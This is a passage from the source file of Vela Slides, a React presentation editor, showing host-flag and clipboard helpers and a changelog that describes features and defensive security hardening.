// © 2025-present Rui Quintino. Vela Slides — licensed under ELv2. See LICENSE.
import { useState, useReducer, useEffect, useLayoutEffect, useRef, useCallback, useMemo } from "react";
import { ChevronLeft, ChevronRight, Maximize2, Minimize2, Plus, X, Presentation, Download, Upload, Search, FileDown } from "lucide-react";
import * as _LucideAll from "lucide-react";


// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// VELA — Slide Engine powered by Vera AI
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
//
// ⚠️  AI INSTRUCTION — READ BEFORE ANY EDIT:
//     On EVERY code change, you MUST:
//     1. Increment VELA_VERSION minor: "5.0" → "5.1" → "5.2" etc.
//     2. Add a VELA_CHANGELOG entry at the top of the array describing what changed.
//     3. Update SKILL.md version to match VELA_VERSION (both use major.minor format).
//     4. Never skip this. Never batch. Every edit = version bump.
//

const __DEBUG = false;
const dbg = __DEBUG ? console.log.bind(console) : () => {};
const VELA_LOCAL_MODE = false; // overridden to true by serve.py for local preview
const VELA_CHANNEL_PORT = 0; // overridden by serve.py with channel server port
const VELA_CHANNEL_TOKEN = ""; // overridden by serve.py; gates the AI channel's /action (local multi-user defense)
const VELA_PRESENTATION_MODE = false; // overridden to true for read-only viewer (agentia-learn)

// ━━━ AI Capability Detection ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Centralized flag: true when an AI backend is reachable (artifact proxy or channel).
// In local mode the channel port must be configured; in artifact mode we optimistically
// assume the Anthropic proxy is available (Claude.ai injects it).
//
// SECURITY (host flags): every host-published `window.__vela*` value is read
// through velaHostValue, which returns the value only when it has the exact
// expected type and is not a DOM object. The page's global object can resolve
// a name to something the host never assigned, so presence or truthiness of a
// global is not proof that a trusted shell or harness set it. Fail closed:
// anything else reads as "not set". Do not add a direct `window.__vela*` read.
function velaHostValue(name, kind) {
  if (typeof window === "undefined") return undefined;
  let v;
  try { v = window[name]; } catch (_) { return undefined; }
  if (v == null) return undefined;
  if (kind === "boolean") return typeof v === "boolean" ? v : undefined;
  if (kind === "string") return typeof v === "string" ? v : undefined;
  try {
    if (typeof Node === "function" && v instanceof Node) return undefined;
    if (kind === "function") return typeof v === "function" ? v : undefined;
    if (kind === "object") {
      if (typeof v !== "object") return undefined;
      const proto = Object.getPrototypeOf(v);
      return (proto === Object.prototype || proto === null) ? v : undefined;
    }
  } catch (_) {}
  return undefined;
}
const velaAIAvailable = () => {
  if (typeof window !== "undefined" && typeof document !== "undefined" &&
      document.documentElement.dataset.velaDemoRunning === "true" &&
      typeof window.__velaDemoAI?.nextStep === "function") return true;
  // Neutralino desktop runtime: the shell installs a CLI-backed sender;
  // AI availability follows whether that probe succeeded.
  const agentReady = velaHostValue("__velaAgentReady", "boolean");
  if (agentReady !== undefined) return agentReady;
  return VELA_LOCAL_MODE ? !!VELA_CHANNEL_PORT : (typeof window !== "undefined" && window.self !== window.top);
};
const VELA_AI_UNAVAILABLE_MSG = "AI features not enabled — no API channel detected";

// True only when running as a Claude.ai artifact (the Anthropic proxy that meters
// tokens). Desktop (Neutralino agent) and local serve.py bill nothing through the
// artifact proxy, so token/cost stats are meaningless there and are hidden. (CR)
const velaIsArtifactMode = () => {
  if (typeof window === "undefined") return false;
  if (velaHostValue("__velaAgentReady", "boolean") !== undefined || velaHostValue("__velaAgentInfo", "object")) return false; // Neutralino desktop
  if (VELA_LOCAL_MODE) return false; // serve.py local preview
  return window.self !== window.top; // Claude.ai renders artifacts inside an iframe
};

// React hook: re-renders the caller when AI availability changes. velaAIAvailable()
// is a plain read of window.__velaAgentReady, which the Neutralino shell flips
// asynchronously once agent detection finishes and announces via a
// "vela-agent-update" event. Components that gate buttons on AI must subscribe,
// or they keep a stale disabled state until some unrelated re-render (e.g. the
// first Vera message) happens to refresh them. Artifact / serve.py runtimes never
// dispatch the event, so this simply returns the initial value there.
const useAIAvailable = () => {
  const [ok, setOk] = useState(velaAIAvailable);
  useEffect(() => {
    const sync = () => setOk(velaAIAvailable());
    sync(); // catch a flip between first render and effect mount
    window.addEventListener("vela-agent-update", sync);
    return () => window.removeEventListener("vela-agent-update", sync);
  }, []);
  return ok;
};

// Clipboard helper — Clipboard API is blocked in Claude.ai artifact iframes
// Uses execCommand('copy') fallback with a temporary textarea
const velaClipboard = (text) => {
  const fallback = () => {
    const ta = document.createElement("textarea");
    ta.value = text; ta.style.cssText = "position:fixed;left:-9999px;opacity:0";
    document.body.appendChild(ta); ta.select();
    try { document.execCommand("copy"); } catch {}
    document.body.removeChild(ta);
  };
  fallback();
};

// Copy a slide to the system clipboard as a Vela envelope (cross-tab transfer)
const velaClipboardWriteSlide = async (slide) => {
  const envelope = { _velaSlide: true, v: 1, data: JSON.parse(JSON.stringify(slide)) };
  const text = JSON.stringify(envelope);
  try {
    if (navigator.clipboard?.writeText) { await navigator.clipboard.writeText(text); return true; }
  } catch {}
  try { velaClipboard(text); return true; } catch { return false; }
};

// Read a Vela slide from the system clipboard (returns sanitized slide or null)
const velaClipboardReadSlide = async () => {
  try {
    const text = await navigator.clipboard.readText();
    if (!text) return null;
    const parsed = JSON.parse(text.trim());
    if (parsed?._velaSlide && parsed.data && typeof parsed.data === "object") {
      return sanitizeSlide(parsed.data);
    }
  } catch {}
  return null;
};

// Copy N slides to the system clipboard. A single slide is written in the legacy
// single envelope ({_velaSlide}) so older Vela builds can still paste it; two or
// more slides use the multi envelope ({_velaSlides, data:[...]}). Order preserved.
const velaClipboardWriteSlides = async (slides) => {
  const arr = (Array.isArray(slides) ? slides : [slides]).filter(Boolean);
  if (arr.length === 0) return false;
  const clone = JSON.parse(JSON.stringify(arr));
  const envelope = arr.length === 1
    ? { _velaSlide: true, v: 1, data: clone[0] }
    : { _velaSlides: true, v: 1, data: clone };
  const text = JSON.stringify(envelope);
  try {
    if (navigator.clipboard?.writeText) { await navigator.clipboard.writeText(text); return true; }
  } catch {}
  try { velaClipboard(text); return true; } catch { return false; }
};

// Read N slides from the system clipboard (returns array of sanitized slides).
// Accepts BOTH the new multi envelope ({_velaSlides}) and the legacy single
// envelope ({_velaSlide}) so old single-slide clipboards still paste.
const velaClipboardReadSlides = async () => {
  try {
    const text = await navigator.clipboard.readText();
    if (!text) return [];
    const parsed = JSON.parse(text.trim());
    if (parsed?._velaSlides && Array.isArray(parsed.data)) {
      return parsed.data.map((s) => sanitizeSlide(s)).filter(Boolean);
    }
    if (parsed?._velaSlide && parsed.data && typeof parsed.data === "object") {
      const s = sanitizeSlide(parsed.data);
      return s ? [s] : [];
    }
  } catch {}
  return [];
};

const VELA_VERSION = "13.102";
const VELA_CHANGELOG = [
  { v: "13.102", d: ["Deck theme: a deck can set colour tokens (bg, fg, muted, accent, accent2, line) and fonts (display, body, mono) in `theme`; the editor and Present use them.", "A slide can override the deck theme with its own `theme`; a slide's own bg, color and accent still win.", "Theme values are checked on load: hex colours, a preset id and fonts from a fixed list only.", "Theme fonts (Inter, Plus Jakarta Sans, Space Grotesk, Fraunces, JetBrains Mono) load with the app fonts."] },
  { v: "13.101", d: ["Pasted or dropped animated GIF, WebP and APNG images now keep their animation in the editor and in Present.", "Animated images up to about 2 MB and 2000×2000 px are kept as they are; a larger one, or one past the deck's image limit, is added as a still image, with a notice.", "A deck save the host refuses (for example, a deck that is too large) now shows a Save failed notice until a save succeeds.", "PPTX export: GIF images get the image/gif content type.", "validate and assemble warn when a deck is over the 5 MB Claude.ai save limit."] },
  { v: "13.100", d: ["Search: an exact phrase ranks first (also through bold, italic or hyphens), then words close together, then words in one field; title before body.", "Search: common words count less than rare words (deck-level weighting).", "Search: accents are optional — \"codigo\" finds \"código\" and the other way round; highlights keep the original text.", "Search: much faster on large decks (search text is prepared once per slide).", "Present search and the result grids use the same relevance order; the Present footer stays in slide order."] },
  { v: "13.98", d: ["Editor search: matched slides show as a preview grid in place of the canvas (desktop).", "Enter or a click opens the slide; the Grid / Canvas button switches back.", "Present search shows the same preview grid.", "Images, SVGs and diagrams: a click no longer opens the zoom (it reaches the slide); use the zoom badge (bottom right; keyboard and touch work). Thumbnails have no zoom badge.", "Zoom: the overlay now takes the slide background, so SVG text on a light slide stays readable."] },
  { v: "13.97", d: "Skill: the description now names the Playwright screenshot runbook for repo checkouts." },
  { v: "13.96", d: ["Security (hardening, low): deck sanitizers now run in linear time on malformed text and no longer stop on unexpected value types.", "Deck import: slide, block, list-item and branding fields are held to their real type, range and count.", "One shared rule for list items, and one for branding on import, reload and edit.", "Deck text filter: no markup opener can stay in the output; a run of '<' directly before a letter is removed whole.", "Branding: a color is checked, never cut; footer text keeps the typed characters.", "Deck validator: a file that cannot be read gives a normal error; the error report is bounded; warnings never change the result.", "Regression tests added."] },
  { v: "13.95", d: ["Security (hardening, low): Deck SVG: attributes are now judged by namespace and local name against an explicit allowlist, so alternative spellings and unknown attributes are dropped.", "Deck SVG: links follow the block-link rule (web and mail links, and links inside the same SVG); other link forms are dropped.", "Deck SVG: an external link opens in a new tab; link navigation attributes from the deck are not kept.", "Deck SVG: size and work limits keep the sanitizer time in proportion to the input; an SVG above the limits is dropped.", "Regression tests added."] },
  { v: "13.93", d: ["Security (hardening, low): Desktop: the agent gatekeeper no longer writes its startup secret to the extension log.", "Regression tests added."] },
  { v: "13.92", d: ["Dev: headless UI test battery parks the pointer outside the page, so newer headless browsers send no hover events to Present.", "Dev: a layout test accepts the alignment names that newer Chromium reports."] },
  { v: "13.91", d: ["Security (hardening, low): host-published state flags are now read by exact type through one shared helper, so page content cannot stand in for a host signal.", "Deck SVG: element ids in the app's reserved name space are dropped; other ids and their references stay.", "Regression tests added."] },
  { v: "13.90", d: ["Search: finds the visible text inside SVG blocks.", "Editor search: results sort by relevance (title and headings weigh more, then hit count).", "Search: several words find a slide that has all of them, in any block; \"quotes\" search an exact phrase.", "Present: the mouse wheel moves on from a section with no slides, and skips what the arrow keys skip."] },
  { v: "13.89", d: ["Dev: headless UI test battery runs about 2.5x faster (compressed page timers, same tests).", "Dev: security tests and waits on real file or image work keep real time.", "Dev: weekly real-time battery run in CI as a safety net.", "Dev: top-bar fit tests check each measured level edge instead of a full width sweep (faster, stricter)."] },
  { v: "13.88", d: ["Present: the Back / Keep here bar now sits above the branding footer, a bottom-left logo and the clock."] },
  { v: "13.87", d: ["Review: a fast second R now closes the Comments panel reliably."] },
  { v: "13.86", d: ["Present: Keep here on a hidden slide from a jump now stays on that slide.", "Present: Esc on a zoomed story image zooms out first, then goes back.", "Present: H on a hidden slide from a jump shows its slide number again.", "Present: Undo of an AI edit shows the edited slide.", "Present: Del, Backspace and H do nothing in Student mode.", "Presenter view: the detour badge shows the correct keys."] },
  { v: "13.85", d: ["Present and Presenter view: E or ✨ AI Edit opens the AI slide edit box; Enter applies, Esc closes the box only.", "Present: an AI edit shows an undo toast (Undo button or Ctrl/⌘+Z).", "AI edit: the result goes to the slide where the edit started; if that slide changes first, the result is dropped."] },
  { v: "13.84", d: ["Present: a jump from the slides TOC or search shows a Back / Keep here bar (bottom left).", "Present: Back (B, Esc or Alt+←) returns to the slide before the first jump; Keep here (K) closes the bar.", "Present: arrows, space and wheel now move on from the found slide; the bar stays."] },
  { v: "13.83", d: ["Present: Del or Backspace deletes the current slide; H hides it (H on a hidden slide shows it).", "Present: an undo toast follows (Undo button or Ctrl/⌘+Z) and returns to the slide.", "Present: the title card and the last visible slide cannot be removed."] },
  { v: "13.82", d: ["Phone (portrait): slides use a one-column layout that fills the screen; text stays near real size.", "Phone: side-by-side columns, split images and grids stack; short cards stay two per row.", "Phone: flows and timelines run top to bottom; stat rows and tables fit the width.", "Phone: images take the full width and shrink before text does; a slide does not run off the screen.", "Phone: a portrait first image keeps the lead position in an image group.", "Phone: story mode shows each image at full width, with the index row under it.", "Phone Present: a bar under the slide has previous, next, slide count and exit; nothing covers the slide.", "Phone editor: the slide tab shows the portrait layout, not a small 16:9 box.", "Hardening: malformed table or size values cannot stall or break a slide (fail-closed type checks; tests added).", "Wide (desktop) view: no layout change."] },
  { v: "13.81", d: ["Editor: search in the slide list (Ctrl+E or /), same engine as Present", "Search: ↑↓ + Enter, highlighted matches, match count; finds text in column layouts, notes and section names (editor)", "Editor: short outline on the matched block when a result opens"] },
  { v: "13.80", d: ["Session end time: set it from the toolbar or the Presenter View.", "Presenter View: clock, time left and pace guidance (ahead / on pace / behind).", "Present: thin pace bar on the slide edge (T hides it).", "Present: optional clock on the slide (C key)."] },
  { v: "13.79", d: ["Present: Ctrl+E search also matches slide text, with a snippet.", "Present: while typing, search also lists hidden slides and slides in collapsed lanes (a detour).", "Present: after a detour, arrows, wheel or Esc return to the slide you left.", "Present: a detour slide shows no slide number; Presenter view shows where you will return."] },
  { v: "13.78", d: ["Images: up to 10 per slide; overflow goes to a new slide.", "Images: drag image files from your computer onto a slide.", "Images: drag tiles to reorder.", "Story mode: present a slide's images one by one.", "Export: expand story slides to one page per image (PDF/PPTX).", "Text: Ctrl+U underline is saved and shows everywhere (++text++).", "Images: dropped files use the same ordered, safe queue as pasted images.", "Story mode: grid tiles keep a one-line title row, so tiles align.", "Vector PDF: text after bold/italic/underline/link keeps its space and letter spacing.", "Drop: images dropped outside a slide show a hint; a deck file dropped with images still loads.", "Slide toolbar stays on one row; labels change to icons when space is short."] },
  { v: "13.77", d: ["Two-column slides: edits to a column block (link, text, hide, delete) are saved; before, they were lost.", "Link boxes accept a bare domain (example.com) or an email address; before, these were saved as an empty link.", "Desktop: outside edits to decks up to 50 MB now reload live (was 5 MB).", "Present: Esc exits fullscreen, also inside Claude.ai artifacts.", "Esc closes the gallery, presenter view, image zoom or an open dialog first.", "Present toolbar: removed the duplicate gallery icon; presenter view uses a notes icon.", "Image zoom fills the window again (it was limited to the scaled slide).", "Zoom: arrow keys step through the images on the slide; past the first or last image they close the zoom.", "Present toolbar stays faint until you point at it.", "Editor: Ctrl+E toggles the TOC (as in present mode); [ also works with AltGr keyboards."] },
  { v: "13.76", d: ["TOC: dragging a slide or section near the list edge auto-scrolls the list.", "TOC: moving a slide to a section in an earlier lane no longer loses the slide.", "Images: a pasted image on an empty slide fills the slide, not one half.", "Images: grids pick rows and columns by image aspect ratio.", "Images: solo and wide images fill the free slide area.", "Images: images shrink to fit, so text below an image stays on the slide.", "Editing: all text in checklist, comparison, matrix, number-row, progress and flow blocks is editable inline.", "Checklist: type a status name to change the status; custom status labels survive compact/turbo formats."] },
  { v: "13.75", d: ["Editor: mark slides reviewed (✓); Review cycle makes arrow keys skip reviewed slides.", "View switch (editor | presenter | gallery) next to Present.", "Gallery: hide/unhide a slide beside delete; TOC: delete icon on slide rows (undoable).", "Fullscreen nav icons stay visible on any slide background.", "Branding: right-side settings pane; accent line removable at 0px.", "Block toolbar stays visible on full-bleed images; link badges sit right after the text.", "Vector PDF: € and other WinAnsi symbols render as text at correct size.", "validate: reports a gradient in solid-color bg fields (use bgGradient).", "Opening or switching a deck keeps lane/module ids.", "Desktop: window title shows the deck title; keyboard works after alt-tab; AI agents detected on first start; HTML export fixed."] },
  { v: "13.74", d: ["Security: CLI output now neutralizes terminal control sequences in deck text (CWE-150 class), closing a display-spoofing channel.", "Security: the machine-readable --json output is fully escaped for the same class.", "Added one canonical output encoder, a CI gate keeping every CLI output path routed through it, and regression tests."] },
  { v: "13.73", d: ["Security (High): hardened the deck-injection build path — trusted app source is now transformed before untrusted deck data is injected.", "Security: added a fail-closed integrity check that refuses to write an artifact whose trusted bytes changed.", "Local preview server: same injection-last ordering applied to its HTML build path.", "Tests: added build-pipeline trust-boundary regression coverage."] },
  { v: "13.72", d: "Demo: synchronized the bundled product-tour deck and its content fingerprint." },
  { v: "13.68", d: "Layout: contained and balanced images in mixed and media-only columns while preserving alignment." },
  { v: "13.67", d: "Reliability: fixed the AI slide adder sometimes leaving the wrong slide selected after inserting a new AI slide." },
  { v: "13.66", d: "Reliability: stopping timing estimation or Alternatives now always clears the busy indicator, fixing a case where it could stay stuck after cancelling." },
  { v: "13.65", d: "Tests: the toolbar AI-edit isolation test now waits for the deck-epoch reset before reopening Quick Edit, removing a rare timing race in that check." },
  { v: "13.64", d: ["Reliability: replacement decks now clear AI editor panels, drafts, previews, and errors.", "Reliability: stale editor requests can no longer release or update newer work.", "Tests: added overlapping editor-request coverage."] },
  { v: "13.63", d: "Tests: the toolbar AI-edit isolation test now closes its own open editor, so it no longer blocks the product tour check for later tests." },
  { v: "13.62", d: ["Reliability: AI results from replaced decks are discarded across chat, Teacher, and slide tools.", "Local AI: timeouts now finish accurately without waiting for an unavailable late reply."] },
  { v: "13.61", d: ["Demo: restored work now saves after the product tour without saving tour-only state.", "Tests: strengthened AI activity, PowerPoint preview, and tour feature-map checks."] },
  { v: "13.60", d: ["Demo: completed product-tour isolation for all AI and late-reply work, deck switches, malformed state, and exact demo content.", "Tests: added shared AI-activity and immutable startup-deck coverage."] },
  { v: "13.59", d: ["Demo: strengthened product-tour isolation for active AI work, editor drafts, deck identity, and undo state.", "Local preview: canceled pending saves safely when a deck changes.", "Tests: connected the PDF no-download check to the real download control."] },
  { v: "13.58", d: ["Demo: the product tour now waits for active Vera work to finish and runs only with the bundled demo deck.", "Tests: demo-map validation now requires each named test hook to exist exactly."] },
  { v: "13.57", d: "Tests: raised four UI-battery wait budgets (gallery-open, product-tour completion/stop/callout checks) so a slower CI host does not flake near-miss timeouts." },
  { v: "13.56", d: ["Demo: the tour card no longer paints in the wrong corner for one frame before jumping to the target — it now stays hidden until the target is known, with a short bounded fallback so a scene is never silently hidden.", "Demo: updated the closing scene's headline and supporting line."] },
  { v: "13.55", d: ["Demo: added a 20th distinct showcased state — jumping from the gallery straight to the Smart Merge slide, its built-in update conflict resolver — instead of just idling in the gallery.", "Demo: added a generated, CI-checked feature index (DEMO_FEATURES → DEMO_MAP.md) so every showcased state has a verifiable id, deck slide, test hook, action, assertion, and cleanup."] },
  { v: "13.54", d: ["Demo: rebuilt the product tour as a 21-scene, ~115s LinkedIn-ready walkthrough — opens on the runtime version and the AI-disclosure line, covers 19 features (outline, semantic blocks, inline edit, gallery, branding, review, presenting, presenter dashboard, student mode, Improve/Edit-with-AI/Variants, Vera, CLI/skill, desktop, PDF and PowerPoint export), and marks 6 post-13.0 features with a compact NEW badge.", "Demo: inline editing and the Vera prompt now type with realistic pauses, one typo, and a visible correction instead of an instant paste; the inline edit still cancels and never saves.", "Demo: PDF and PowerPoint export now run for real until small slide previews appear, then close before any download.", "Demo deck: compacted to a focused 21-slide current-product tour with no empty modules or stale release labels; all 6 newer semantic block types kept.", "Tests: expanded contract and in-app coverage for the new scene order, feature/badge count, typed-and-corrected input, and export-preview cues."] },
  { v: "13.53", d: "Demo: the inline-edit scene now shows a visible temporary title change." },
  { v: "13.52", d: "Demo: the Vera scene now identifies its response when earlier chat messages are present." },
  { v: "13.51", d: "Demo: the Vera scene now waits on its visible response and tool trace instead of duplicate internal state." },
  { v: "13.50", d: "Demo: made the built-in Vera scene reliable during real-time recording and slower browser loads." },
  { v: "13.49", d: "Demo: Vera now checks the live deck with a safe built-in response, with no network call, token cost, or saved change." },
  { v: "13.48", d: ["Demo: replaced the old exhaustive script with an 83-second product tour of the editor, semantic blocks, gallery, presenter tools, Vera, and PowerPoint setup.", "Demo: no automatic AI calls, exports, downloads, or external links; stop and skip now cancel work and restore the prior app state.", "Flow loop connectors now use valid SVG line geometry in editor and gallery views."] },
  { v: "13.47", d: "release: regenerated the shipped Vela bundle and packaged artifact for the next release" },
  { v: "13.46", d: ["security: hardened the deck-SVG CSS filter against indirection-based bypasses of its value checks", "security: inline style on deck SVG is now restricted to an allowlist of paint/text properties", "security: CSS values in deck SVG are now restricted to an allowlist of functions as well as properties", "security: the shared CSS value filter and url() encoder now fail closed on the same class", "regression tests added (real-browser + sanitizer round-trip)"] },
  { v: "13.45", d: "internal: split modal/dialog components out of part-app.jsx into part-app-modals.jsx, no functional change" },
  { v: "13.44", d: "internal: split part-uitest.jsx's suite battery into part-uitest.jsx + part-uitest2.jsx, no functional change" },
  { v: "13.43", d: "internal: split SlidePanel out of part-slides.jsx into part-slidepanel.jsx, no functional change" },
  { v: "13.42", d: "internal: split PDF/export part-files for maintainability, no functional change" },
  { v: "13.41", d: "internal: generated code map (CODEMAP.md) + CI freshness gate, no functional change" },
  { v: "13.40", d: "internal: finer part granularity (slide chrome part) + section banners, no functional change" },
  { v: "13.39", d: "internal: document the editor-chrome positioning model in the canvas part, no functional change" },
  { v: "13.38", d: "internal: part-file splits for maintainability, no functional change" },
  { v: "13.37", d: "internal: part-file manifest + routing docs, no functional change" },
  { v: "13.36", d: ["CI hardening: the SVG-<style> recurrence guard now scans every part-file (not a hardcoded list that had drifted), forbids built-in prototype tampering that the sanitizer's tag lookup relies on, requires the redress/overlay tests to keep their real assertions, and fails (never skips) if the sanitizer source can't be located. Added a PART_ORDER-completeness guard.", "Housekeeping: added the missing license header to the PPTX export part-file."] },
  { v: "13.35", d: ["Security (High): the SVG inline style filter now also rejects CSS layout/positioning (position/inset/z-index/pointer-events/viewport-sizing), closing a UI-integrity gap where a positioned SVG element could overlay or clickjack app chrome from a non-clipped diagram panel — the same redress/clickjack class, via the inline-style path rather than the <style> element. SVG paint styling is unaffected.", "CI hardening: security sanitizer regression tests are now un-skippable at runtime (a skip is failed), and the allowlist-tamper guard also catches aliased membership overrides — closing seams where a regression could reach green CI."] },
  { v: "13.34", d: ["CI hardening: the SVG-<style> exclusion lint now also rejects runtime tampering with the tag allowlist (membership-method override / reassignment), and requires the real-runtime redress regression test to always run (security UI tests can't be marked skippable) — closing two seams where the element could be re-admitted with green CI.", "Test fix: the student-mode teacher-panel tests now navigate to a notes-free slide instead of being AI-gated, restoring real coverage of the panel shell."] },
  { v: "13.33", d: ["Test integrity: the in-app UI battery now fails a test whose assertion returns false — previously only a thrown error failed a test, so return-based checks (incl. the SVG-<style> redress regression) never failed. Corrected 5 pre-existing tests this surfaced (4 AI-gated, 1 stale selector).", "CI: hardened the SVG-<style> exclusion lint to verify runtime semantics — it now rejects dynamic or escaped allowlist constructions that could re-admit the element past a byte-level check."] },
  { v: "13.32", d: ["Security (High): the deck SVG sanitizer no longer allows a `<style>` element, closing a UI-integrity gap where document-global CSS could restyle/relocate/re-label the app's own controls (a redress class, escalatable to clickjacking a one-click action). Deck paint uses element-local presentation attributes instead.", "Added a new UI-integrity threat-model invariant, a browser regression test proving deck SVG cannot affect app chrome, and a lint guard preventing re-introduction."] },
  { v: "13.31", d: "Security (defense-in-depth): unified table-cell Markdown escaping into one complete pass (backslash escaped alongside pipe), resolving a static-analysis incomplete-escaping finding; no behavior change." },
  { v: "13.30", d: ["Security (defense-in-depth): adversarial review hardened the 13.29 fixes to rock-solid. The dev-server deck listing now refuses to follow a symlinked entry at open time, closing a check/use race rather than relying on a prior path check. Markdown export now applies complete Markdown-context output encoding to every deck-text field at the sink — link/image destinations, reference-style syntax, raw HTML and autolinks, code fences and tables — with matching HTML-stripping of the contributing text fields at import.", "Extensive regression tests added."] },
  { v: "13.29", d: ["Security (Medium, defense-in-depth): the local dev-server deck listing now enforces the same folder-containment check as every other file endpoint, closing a symlink-escape information disclosure.", "Security (Medium): the local AI channel now requires an authentication token unconditionally and no longer treats a request's Origin as an access boundary, closing an opaque-origin cross-origin access class.", "Security (Low, defense-in-depth): Markdown export now routes deck text through the shared URL-scheme allowlist and Markdown-context output encoding, reaching parity with the live renderer and closing a link/image injection class.", "Regression tests added across all three."] },
  { v: "13.28", d: ["Security (defense-in-depth): every deck color that reaches a URL-auto-loading CSS sink now passes through the allowlist color encoder (fail-closed), closing a CSS auto-load beacon gap where the ingress denylist was the only guard on a few render sinks.", "CI: a new lint enforces this encoder-gating at every such sink so the pattern can't regress.", "Regression tests added."] },
  { v: "13.27", d: ["Security (defense-in-depth): brand style sinks are now encoder-gated at render and re-sanitized on load, closing the same class of gap fixed for slide/block styles in 13.26.", "Regression tests added."] },
  { v: "13.26", d: ["Security (Medium, defense-in-depth): closed a fail-open gap in the deck CSS scrubber where a non-string value on a color/layout key could bypass sanitization and reach a rendered style property; scrubbing is now fail-closed by type.", "Security (defense-in-depth): background/gradient style sinks are now additionally output-encoded at render, and persisted decks are re-sanitized on load, not just on import.", "Regression tests added, including type-fuzzing across the affected fields."] },
  { v: "13.25", d: ["Security (defense-in-depth): the deck sub-object scrubber now fails closed at its nesting limit — over-deep structures are dropped instead of passed through unscrubbed.", "Security (defense-in-depth): sub-object CSS scrubbing now covers the background/mask/filter property families, matched on a normalized key stem.", "Build: the release bundle's test-hook assertion now matches the test-global naming convention, and the in-bundle UI battery is fenced and runtime-gated like the other test hooks.", "Behavioral regression tests added for all of the above."] },
  { v: "13.24", d: ["Security (defense-in-depth): deck sub-objects (list items, grid cells, matrix quadrants, comparison points) are now hardened recursively — CSS color/layout/style scrubbing at every level plus dropping the internal-use key namespace.", "Security (defense-in-depth): nested grid-cell block arrays now honor the same per-slide breadth cap.", "Desktop: watcher deck reads are re-checked against the size cap after reading, closing a stat/read race.", "Build: the desktop ship bundle now strips internal test hooks while keeping the production save channel.", "CI: key-drift lint also catches bracket-notation reads; docs state its exact scope.", "Regression tests added across all of the above."] },
  { v: "13.23", d: "TOC: clicking a slide row then immediately pressing an arrow key no longer loses the keypress — the row's selection now commits synchronously so the following nav lands." },
  { v: "13.22", d: ["Security (defense-in-depth): deck import now builds slide/block data from an explicit key allowlist instead of copying input, drops an internal-use key namespace at ingress, and bounds recursion depth on nested block structures.", "Security (defense-in-depth): the slide accent custom property stays encoder-gated and CSS type-registered, closing a residual inline-style exfil path.", "Desktop: save writes are now verified by reading the file back, with bounded, size-capped watcher reads.", "Release builds strip internal test hooks from the shipped bundle.", "Security (defense-in-depth): unified the deck-JSON script-injection escaping used by the Python and JS build paths, with a parity test keeping them in sync.", "CI: new drift guards keep the deck key allowlist and the release bundle in sync with the source.", "Regression tests added across all of the above."] },
  { v: "13.21", d: "Outline (TOC) keyboard nav now moves the shown slide — arrow keys keep one selection cursor in sync with the preview (no freeze after clicking into the outline); collapsed sections navigate section-by-section, landing on each section's first slide." },
  { v: "13.20", d: ["Gallery now renders section title-card slides as they present.", "TOC: arrow-key collapse/expand for sections, with a current-slide marker on collapsed sections.", "Balanced multi-image paste layouts — side-by-side and grids, up to 5 images per slide; grid images now render at full height instead of collapsing.", "Consistent “AI working” animation across all AI edits, including chat; switching modules no longer flashes the settle on an untouched slide.", "Desktop save reliability: retry/verify with a visible save-status indicator (no more silent stalls)."] },
  { v: "13.19", d: ["Reorder items inside a block — hover any point/card/step in edit mode and use the ▲▼ arrows (next to delete) to move it up or down. Works across bullets, checklists, grids, timelines, comparisons and more.", "Security (defense-in-depth): closed a mutation-XSS gap in the deck SVG sanitizer where an event handler could survive on a <style> element, and added layered backstops — a namespace-validity invariant and an output-side re-parse check that rejects any markup a handler/script would survive on the HTML render.", "Desktop shell: the filesystem guard is now frozen and refuses whole-volume, shallow, and OS-critical system roots, further capping file read/write blast radius.", "Regression tests added for all of the above."] },
  { v: "13.18", d: ["Present view now has an Edit toggle (✎ button, or Shift+E) that turns on inline click-to-edit while presenting — off by default so the audience sees a clean slide; resets each time you leave Present.", "Security (High): hardened the SVG <style>/presentation-attribute CSS filter against a CSS-URL exfil-beacon bypass — external and scheme-relative references are now rejected on token presence rather than on a well-formed match, and at-rules (@import/@font-face) are refused. Closes a zero-click render-time fetch on the host runtimes where the deck sanitizers are the sole backstop.", "Added malformed-input regression tests exercised against the real browser sink."] },
  { v: "13.17", d: "Ctrl/⌘-click a section's collapse arrow in the list to collapse or expand every section at once — plain click still toggles just that one section." },
  { v: "13.16", d: "Fixed a race where opening/reloading a deck appended a spurious empty \u201CNew section\u201D each time — the empty-deck seed no longer fires against a deck that is still loading." },
  { v: "13.15", d: "Move a slide/selection to another section with Ctrl/⌘-click on the destination to move it \u201Cout\u201D while keeping focus in the current section on the next slide (or the first slide of the following section when you move the last one) — plain click still follows the slide into its new section." },
  { v: "13.14", d: "Opening/switching a deck now always lands on the first slide of the first non-empty module — a deck switch that preserved a stale selection (e.g. an empty leading section) no longer leaves the editor showing \u201CNo slides yet.\u201D" },
  { v: "13.13", d: "Multi-slide delete / paste / move now undo in a single step (one gesture = one Ctrl+Z)." },
  { v: "13.12", d: ["Multi-select slides in the section list (shift/⌘-click) and copy them all with Ctrl/⌘+C — paste (Ctrl/⌘+V) into the same deck or another Vela deck, order preserved; old single-slide clipboards still paste.", "Right-click a slide in the list for a context menu: Move → section, Duplicate, Delete, Hide/Show.", "Move-slide section picker now has a search box, a wider scrollbar, and the mouse wheel scrolls the list instead of changing the slide."] },
  { v: "13.11", d: ["Editor now opens straight into the first slide of the first non-empty module — no more blank editor on load.", "Centered headings render centered in the editor too (a left icon no longer left-aligns centered text), matching Present mode.", "Editor slide viewport is a fixed 16:9 box and the slide toolbar (AI Edit / Improve / …) stays put across slides of differing content."] },
  { v: "13.10", d: ["Security (defense-in-depth): PDF export now routes every hyperlink target through the single audited PDF-string encoder, closing a PDF literal-string injection where a crafted deck link could inject PDF action syntax. Both the raster and vector export paths share one encoder now.", "Regression tests added."] },
  { v: "13.9", d: ["Security (defense-in-depth): closed a URL-sanitizer scheme-allowlist bypass affecting exported hyperlink targets — deck links are now validated and emitted as a single canonical form, and malformed or non-http(s)/mailto references are rejected before they reach PowerPoint/PDF export.", "PowerPoint export re-validates hyperlink targets at the external-relationship boundary.", "Regression tests added."] },
  { v: "13.8", d: ["Skill packaging moved to the dev toolchain — the shipped CLI now does deck author→ship only, not skill self-packaging.", "Hardened the skill-archive builder to skip symlinks and keep every archive member's source within the skill root; regression tests added."] },
